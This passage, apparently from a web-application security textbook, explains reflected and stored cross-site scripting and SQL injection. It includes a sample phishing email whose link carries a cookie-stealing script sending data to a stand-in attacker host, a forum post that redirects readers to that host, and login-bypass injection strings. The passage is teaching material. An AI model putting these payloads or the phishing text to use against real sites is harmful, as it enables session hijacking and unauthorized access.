
craft the URL with JavaScript, known as the XSS payload, and send it to the legitimate user of the site. Upon clicking the malicious link, the attacker's site will be in possession of the session credentials of the particular Web site for which the attacker wants to gain access. It is interesting to note an important point here. The cookies from a particular Web server can only be used to authenticate to the same server/application. Therefore, the attacker cannot use his attacker page to lure individuals into providing session details. The XSS vulnerability in the victim site is used as the weapon by the attacker to obtain the session credentials of the victim Web application. Another interesting point to note here is that the legitimate user's browser executes the malicious JavaScript, because it believes that the JavaScript has originated from the legitimate application. The browser does not (apparently) violate the "same-origin policy," and that is why, although the script originates from elsewhere, it is able to gain access to the cookie, which has been issued by the legitimate application.

A phishing attack ideally exemplifies this type of an attack. The attacker sends the malicious URL containing the XSS payload to the unsuspecting user. Popular Web sites like PayPal and eBay were also the victims of phishing-based XSS attacks. The attacker sends the user an email saying something on the lines of the following:

From: customer.care@legit-web-application.com
To: unsuspecting.user@mailsite.com
Subject: Account Maintenance activity
Dear User
Application maintenance activity for all the users of legit-web-application has been scheduled between the 21st and 23rd September 2009. The next time you login to your account, please click on the following link to activate the maintenance activity for your account.
https://www.legit-web-application.com/app/errorPage.jsp?infoMessage=%3Cscript%3Evar+img=new+Image();img.src=%3Dhttp://www.i-am-attacker.com/foo?uid=12%26document.cookie%3C/script%3E
Please perform this activity to avoid any disruptions in your service
Regards
Customer Care Team – Legit-Web-Application.

A user would not suspect any foul play based on this email. Firstly, the Web site mentioned in the email is the domain of the legitimate Web application. The user does not understand that the XSS vulnerability has been identified by an attacker in the legitimate Web application. Moreover, the user is lulled into a false sense of comfort because of the presence of https, which means that the connection is encrypted. Several popular Web sites all over the world like PayPal and eBay fell prey to phishing attacks, where the XSS vulnerabilities on their Web sites were used to perpetrate session hijacking attacks, where their users would trust an email from them and click on the link, thereby causing their session credentials to be transmitted to an attacker.

Reflected XSS, as can be seen from the above example, is a product of the value of the application. Reflected XSS on an informational site may not be as dangerous or nefarious in intent as a reflected XSS vulnerability on an Internet banking Web site. Session credentials being lost to an attacker on an Internet banking site could have disastrous results, where amounts could be transferred and customer identities could be stolen.

## 5.4.2.1.2 Persistent XSS

Persistent XSS, also known as Stored XSS, is the type of XSS where the malicious JavaScript entered by one user is stored in the database of the application and then displayed to the other users of the application, without being sanitized or padded in any way. Stored XSS is the most dangerous type of cross-site scripting vulnerability. Stored XSS is also referred to as persistent XSS. It is very commonly found in Web sites that allow end-user interaction. For instance, in a public forum, the message left by a particular user may be seen by other users in the forum. Other users may post replies to the question entered by a particular user in the forum. If a particular user leaves a question with a malicious JavaScript embedded in the message and another unsuspecting user views the page where the malicious user has posted his question, then the code would execute and the unsuspecting user's session credentials could be stolen.

Stored XSS can also be used for more devastating type of attacks. The attacker may post the JavaScript to surreptitiously redirect the user to a malicious Web site where malware would be dished out to the user. XSS worms propagate through this method, where the user is maliciously redirected to another site because of the XSS vulnerability on one page and the site uploads malware to the user.

Let us consider a simple example of a stored XSS attack. The attacker logs in to a legitimate Internet forum site and enters the following question:

```
Name: iAmA@TaCkEr
Subject: Microsoft Word File and Java
Please tell me how to read a Microsoft Word file using Java. I am using
Apache POI Libraries, but I am not able to understand. Is there a simpler
way to read Microsoft Word files using Java.
<p onmouseover='document.write("<META HTTP-EQUIV='refresh' content='0', url=http://www.i-am-attacker.com">')">Some of my code snippets are
available for view </p>
```

Owing to the message posted above, if an unsuspecting user opened up the page containing this vector and passed the mouse over the message, then the user is redirected to the attacker's site.

Stored XSS is extremely dangerous because attackers can store malicious JavaScript in html elements like <div>, <p>, and <iframe>.

## 5.4.2.2 SQL Injection

Enterprise Web applications usually connect to databases for the storage and retrieval of information. Structured Query Language (SQL) is the query language relational databases, using which data in a database can be queried and/or manipulated. The Web application will have the ability to construct several SQL queries, and these applications, based on the user's requirements, construct SQL queries on the fly to perform appropriate database operations. These statements, if constructed in a non-secure manner, can lead to a host of security issues. SQL injection is one of the most dangerous Web application vulnerabilities. SQL injection can even lead to the attacker gaining complete control over the database server. Although SQL injection vulnerabilities in Web applications are harder to find, as compared to cross-site scripting, it is an exploit with a great deal of substance and the damage it can cause is much more widespread than that caused by most other Web application attacks.

Let us consider an example of a basic SQL injection attack. A Web application allows the user to input the user's name and query the user's details from the user database. The query would probably be written like so:

```
SELECT * from USERS where user_name='myValue';
```

Now assume that the user manipulates this query in the following manner. Instead of typing the value "myValue," the following is typed: myName' OR 1=1 --

```
SELECT * from USERS where user_name='myName' OR 1=1';
```

If the application does not validate database input, it will cause the entire user table to be displayed to the attacker. The above attack is very simple; the 1=1 condition is a Boolean, which is always true, so when the condition is as so, where the username, myName or 1=1 (an always TRUE condition), then the SELECT * from users queries and displays the entire database table.

SQL injection is much more powerful than just the example given above. It can be used to bypass application logins. Let us explore this with an example:

```
SELECT * FROM users WHERE username='admin' and password='foo';
```

Several Web applications contain form-based authentication, where a database is used to store user information. The aforementioned query traverses the entire users table until it finds the username, 'admin' and the password 'foo'. When the application finds the said information, it authenticates the user into the system and creates a new session for the user. Now, let us explore how this login process can be bypassed with a SQL injection attack. If the attacker knows the username, but not the password, this attack is particularly useful:

```
admin'--
```

The query now is constructed as follows:

```
SELECT * FROM users WHERE username='admin'--' AND password= 'foo';
```

This query essentially means the following:

```
SELECT * FROM users where username='admin'
```

The comment symbol constructs the SQL query into one where only the username is required to authenticate the attacker into the application.

SQL injection attacks have now morphed into sophisticated malware, where the attacker can enter arbitrary SQL queries into an input field and actually be able to take over the database server, thereby exploiting buffer overflow vulnerabilities or command execution vulnerabilities inherent in the database platform and version. These SQL injection worms can actually result in the attacker gaining complete control over the server. In fact, SQL injection malware was the primary cause of the security breach at Heartland Payment Systems in late 2008, which has earned the title of being one of the largest data breaches of all time.

## 5.4.2.3 Malicious File Execution

Malicious file execution is not as pervasive a Web application vulnerability as cross-site scripting and SQL injection, but its effect could even be several times deadlier than XSS or SQL injection. This Web application vulnerability has to do with how the Web application handles stream- or file-based input. Some Web applications directly trust the file- or stream-based inputs entered by

- Details on the Heartland Payment Systems breach: http://voices.washingtonpost.com/securityfix/2009/01/payment_processor_breach_may_b.html
